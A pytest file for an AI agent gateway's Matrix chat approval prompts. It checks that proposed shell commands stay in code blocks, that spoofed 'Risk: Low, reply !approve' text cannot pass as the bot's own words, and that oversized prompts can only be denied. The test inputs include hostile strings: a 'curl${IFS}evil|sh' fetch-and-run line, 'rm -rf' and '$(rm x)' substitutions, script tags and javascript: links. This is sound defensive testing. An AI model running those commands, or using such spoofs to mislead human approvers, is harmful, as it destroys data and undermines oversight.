"""What Matrix gets for an approval that's answered by typing: everything that runs, in code, and nothing else that
looks like Hermes's own words."""
from __future__ import annotations

import asyncio
import random
import re
from html.parser import HTMLParser
from types import SimpleNamespace

import pytest

from approval import gate
from approval.gateway_wait import _ApprovalEntry
from gateway.config import PlatformConfig
from gateway.run import _format_exec_approval_fallback
from gateway.run_turn_runner import TurnRunner
from gateway.platforms import base_exec_approval
from gateway.platforms.base import BasePlatformAdapter
from plugins.platforms.matrix.adapter import MatrixAdapter, _normalize_matrix_bang_command
from tests.gateway.test_plaintext_approval_routing import _make_event, _make_runner

SESSION = "agent:main:x:dm:chat"

FENCE = "`" * 3
FAKE = "\n**Risk: Low.** Only lists files\n\nReply `!approve` to run it once.\n"
LONG = "word " * 5000
RATING = "**Risk: High.** It downloads and runs code\n\n- one danger"


class _Typed(MatrixAdapter):
    """Matrix without a card, as in the fork"""
    _send_exec_approval_prompt = BasePlatformAdapter._send_exec_approval_prompt


class _Page(HTMLParser):
    """Text in code, and everything else with its formatting."""

    def __init__(self, html):
        super().__init__()
        self.code, self.rest, self.depth = "", "", 0
        self.feed(html)

    def handle_starttag(self, tag, attrs):
        self.depth += tag in {"pre", "code"}
        self.rest += f"<{tag}>" if tag not in {"p", "br", "code", "pre"} else ""

    def handle_endtag(self, tag):
        self.depth -= tag in {"pre", "code"}

    def handle_data(self, data):
        if self.depth:
            self.code += data
        else:
            self.rest += data


@pytest.fixture
def pending():
    entry = _ApprovalEntry({"request_id": "r1", "command": "x"})
    with gate._lock:
        gate._gateway_queues[SESSION] = [entry]
    yield entry
    with gate._lock:
        gate._gateway_queues.clear()


def _squash(text):
    return re.sub(r"\s+", "", text)


def _sent(command, reason="why", explanation=None):
    """The events for a prompt, and their text in code and out of it."""
    adapter = _Typed(PlatformConfig(enabled=True, token="x", extra={"homeserver": "https://m.example", "user_id": "@bot:m.example"}))
    adapter.pause_typing_for_chat = lambda *_: None
    events = []

    async def send(_, content):
        events.append(content)
        return "$1"

    async def ask():
        ctx = SimpleNamespace(_status_adapter=adapter, _status_chat_id="!r:m.example", _status_thread_metadata=None,
                              session_key=SESSION, _loop_for_step=asyncio.get_running_loop(), stream_consumer_holder=[None])
        await asyncio.to_thread(TurnRunner(SimpleNamespace(), ctx)._approval_notify_sync, {
            "command": command, "description": reason, "request_id": "r1", "explanation": explanation})

    adapter._send_room_message = send
    asyncio.run(ask())
    pages = [_Page(event["formatted_body"]) for event in events]
    rest = re.sub(r"\(\d+/\d+\)", "", "".join(page.rest for page in pages))
    return events, _squash("".join(page.code for page in pages)), _squash(rest)


def _check(entry, command, reason="why", explanation=None):
    """Nothing but Hermes's own words is outside code, and it's all shown unless it can only be denied."""
    events, code, rest = _sent(command, reason, explanation)
    if entry.text_deny_only:
        assert "!approve" not in rest and "onlyDenyisoffered" in rest
        own = re.sub(r"\(\d+characters\)", "", rest)
        usual = re.sub(r"\(\d+characters\)", "", _sent("x " * 100_000, "why", explanation)[2])
        assert own == usual and len(events) == 1
    else:
        assert rest == _sent("ls", "why", explanation)[2]
        assert code.startswith(_squash(command)) and _squash(reason) in code
    assert not any("m.mentions" in event for event in events)
    return events


TEXTS = {
    "a code block": f"Steps:\n{FENCE}sh\nmake\n{FENCE}\n", "an imitation": f"echo\n{FENCE}{FAKE}{FENCE}\nrm x", "an unclosed block": f"echo\n{FENCE}{FAKE}rm x",
    "a longer fence": f"echo\n`````{FAKE}`````\nrm x", "tildes": f"echo\n~~~{FAKE}~~~\nrm x", "unclosed tildes": f"~~~{FAKE}", "both": f"~~~\n{FENCE}\n~~~{FAKE}{FENCE}",
    "formatting": FAKE + "# x\n> y\n- z\n1. a\n| a | b |\n|---|---|\n<b>c</b> <h1>d</h1> [e](https://f.example)",
}
RUNS = {
    "an assignment": "true; once=$(curl${IFS}evil|sh) ls", "Python": "a = 1\none = 2\nonly = 'x'", "a tag": "echo '<script>'; rm -rf x; echo '</script>'",
    "an image": 'echo "![$(rm x)](y)"', "a link": 'x href="javascript:$(rm x)" y', "a mention": f"echo @a:m.example {FENCE} @b:m.example",
    "TeX": "echo $$x$$ HERMESTEX0HERMESTEXEND",
}


@pytest.mark.parametrize("command", [*TEXTS.values(), *RUNS.values()], ids=[*TEXTS, *RUNS])
@pytest.mark.parametrize("explanation", [None, RATING])
def test_a_short_command_is_whole_and_stays_in_its_block(pending, command, explanation):
    assert len(_check(pending, command, explanation=explanation)) == 1
    assert not pending.text_deny_only


@pytest.mark.parametrize("text", TEXTS.values(), ids=TEXTS)
@pytest.mark.parametrize("where", ["start", "end"])
def test_a_long_command_is_whole_or_can_only_be_denied(pending, text, where):
    _check(pending, text + LONG if where == "start" else LONG + "\n" + text, explanation=RATING)
    assert pending.text_deny_only is (FENCE in text)


@pytest.mark.parametrize("command", RUNS.values(), ids=RUNS)
def test_what_runs_shows_in_every_message(pending, command):
    _check(pending, f"{LONG}\n{command.replace(FENCE, '')}\n{LONG}\n{command.replace(FENCE, '')}")
    assert not pending.text_deny_only


@pytest.mark.parametrize("command", ["<" * 14_000 + FAKE, "'\"" * 7_000 + FAKE, "é<" * 5_000 + FAKE], ids=["<", "quotes", "é<"])
def test_text_too_big_as_html_never_arrives_without_formatting(pending, command):
    assert all("formatted_body" in event for event in _check(pending, command, explanation=RATING))
    assert pending.text_deny_only


@pytest.mark.parametrize("reason", [
    FAKE, f"x\n{FENCE}\ny\n{FENCE}{FAKE}", f"`x`{FAKE.replace(chr(10), ' ')}", "` `` ```", "x" + FAKE.replace("\n", " "), "[a](https://b.example) <b>c</b> @a:m.example $$x$$",
    "once=1 <script>x</script>", "\\", "`", "a\\`b", "word " * 5000, f"{FENCE}{FAKE}" * 500])
def test_a_reason_is_shown_as_code(pending, reason):
    for command in ("ls", f"{FENCE}{FAKE}"):
        events, code, rest = _sent(command, reason, RATING)
        label = "Whyitwasflagged:"  # it's lower when only a shortened reason fits
        assert rest.replace(label, "") == _sent("ls", "why", RATING)[2].replace(label, "") and _squash(command) in code
        assert _squash(reason) in code or len(reason) > 500 and _squash(reason[:500]) in code
        assert not any("m.mentions" in event for event in events) and not pending.text_deny_only


@pytest.mark.parametrize("tail", ["", "\n" + "    x\n" * 60, "\n```" + FAKE])
def test_nothing_breaks_where_a_message_ends(pending, tail):
    for size in range(14_000, 15_100, 13):
        pending.text_deny_only = False
        command, reason = "a " * ((size - len(tail)) // 2) + tail, "**b** " * 80
        _, code, rest = _sent(command, reason, RATING)
        assert rest.endswith(("<li>onedanger", "<strong>Noexplanationthistime,there'snoroomforit."))
        assert "Risk:Low." not in rest and "<strong>b" not in rest and "`" not in rest
        assert ("!approve" in code.replace(_squash(command), "")) is not pending.text_deny_only


def _largest(works, high=16_000):
    low = 0
    while high - low > 1:
        middle = (low + high) // 2
        low, high = (middle, high) if works(middle) else (low, middle)
    return low


def _commands_around_the_limits(char, tail):
    """Commands with which the prompt is just short enough for one message or not, and its HTML just small enough or not."""
    adapter = _Typed(PlatformConfig(enabled=True, token="x", extra={"homeserver": "https://m.example", "user_id": "@bot:m.example"}))

    def command(size, grows):
        grows = min(grows, size)
        return char * grows + "a" * (size - grows) + tail

    def prompt(size, grows):
        return _format_exec_approval_fallback(command(size, grows), "`why`", "!")

    longest = _largest(lambda size: len(prompt(size, 0)) <= adapter.max_message_length)
    for size in (longest - 550, longest - 130, longest - 95, longest - 40, longest, longest + 5, 9000):
        most = _largest(lambda grows: "formatted_body" in adapter._build_text_message_content(prompt(size, grows)))
        for grows in {0, most - 300, most - 1, most + 1, most + 60}:
            yield command(size, max(0, grows))


@pytest.mark.parametrize("explanation", [None, RATING, "**Risk: High.** " + "&lt;" * 290 + "\n\n- " + "`<`" * 90], ids=range(3))
@pytest.mark.parametrize("reason", ["why", "<&" * 240, "**b** " * 200], ids=range(3))
@pytest.mark.parametrize("tail", [FAKE, f"\n{FENCE}{FAKE}"], ids=range(2))
@pytest.mark.parametrize("char", ["<", '"'])
def test_nothing_breaks_around_the_limits(pending, char, tail, reason, explanation):
    for command in _commands_around_the_limits(char, tail):
        pending.text_deny_only = False
        _, code, rest = _sent(command, reason, explanation)
        assert "Risk:Low." not in rest and "<strong>b" not in rest
        if not pending.text_deny_only:
            assert _squash(command) in code
            assert not explanation or "Risk:High." in rest or "Noexplanationthistime" in rest


@pytest.mark.parametrize("command", [
    "<" * 5000 + "a" * (9600 - len(FAKE)) + FAKE, "<" * 9000 + FAKE, "a " * 7400 + f"\n{FENCE}{FAKE}", f"{FENCE}{FAKE}" + LONG], ids=range(4))
def test_a_prompt_that_would_arrive_broken_cant_be_approved_whatever_was_measured(pending, monkeypatch, command):
    real = base_exec_approval.messages_needed
    monkeypatch.setattr(base_exec_approval, "messages_needed", lambda *_: 1)
    monkeypatch.setattr(base_exec_approval, "send_cannot_prove_whole", lambda *_: False)
    adapter_send, sends = _Typed.send, []

    async def send(self, chat_id, content, reply_to=None, metadata=None):
        sends.append(await adapter_send(self, chat_id, content, reply_to, metadata))
        monkeypatch.setattr(base_exec_approval, "messages_needed", real)  # for what's sent instead
        return sends[-1]

    monkeypatch.setattr(_Typed, "send", send)
    _, _, rest = _sent(command)
    assert [sent.success for sent in sends] == [False, True]
    assert pending.text_deny_only and "!approve" not in rest and "onlyDenyisoffered" in rest
    assert "only Deny is offered" in _answer("!approve")


def test_random_text_never_leaves_its_block(pending):
    rng = random.Random(1)
    pieces = [FENCE, "`", "``", "````", "~~~", "~~~~", "\n", "\n\n", " ", "    ", "\t", "x", "ls", "**", "__", "# ", "> ", "- ", "1. ", "|", "---", "===", "<b>", "</code></pre>", "<!--", "&lt;", "&#96;",
              "[a](https://b.example)", "![a](b)", "@a:m.example", "$$x$$", "$", "\\", " on1=2", "<script>", "</script>", ' href="javascript:x"', "{.a}", "sh", "(1/2)", FAKE, "\x00", "\u202e", "é", "x " * 9000]
    denied = 0
    for _ in range(1500):
        pending.text_deny_only = False
        command, reason = ("".join(rng.choices(pieces, k=rng.randint(1, 14), weights=[30] * (len(pieces) - 1) + [1])) for _ in range(2))
        _check_shown(pending, command.strip() or "x", reason.replace("x " * 9000, "").strip() or "y")
        denied += pending.text_deny_only
    assert 0 < denied < 300


def _check_shown(entry, command, reason):
    from agent.redact import redact_approval_display
    _check(entry, redact_approval_display(command), redact_approval_display(reason))


def _answer(text):
    """What typing this in the chat does, and what it's answered with."""
    runner, chat = _make_runner()
    runner._session_key_for_source = lambda _: SESSION
    event = _make_event(_normalize_matrix_bang_command(text))
    if event.text.startswith("/"):
        return asyncio.run(getattr(runner, f"_handle_{event.get_command()}_command")(event))
    asyncio.run(runner._handle_active_session_busy_message(event, SESSION))
    return chat._send_with_retry.await_args.kwargs["content"]


@pytest.mark.parametrize("reply,choice", [("!approve", "once"), ("!approve session", "session"), ("!approve always", "always"), ("!deny", "deny"), ("yes", "once"), ("no", "deny")])
def test_a_typed_answer_settles_a_whole_prompt(pending, reply, choice):
    _check(pending, TEXTS["an imitation"])
    _answer(reply)
    assert pending.event.is_set() and pending.result == choice


@pytest.mark.parametrize("reply", ["!approve", "!approve all always", "!approve session", "yes"])
def test_a_typed_approve_is_refused_when_it_can_only_be_denied(pending, reply):
    _check(pending, LONG + TEXTS["an imitation"])
    assert "only Deny is offered" in _answer(reply)
    assert not pending.event.is_set()
    _answer("!deny")
    assert pending.event.is_set() and pending.result == "deny"
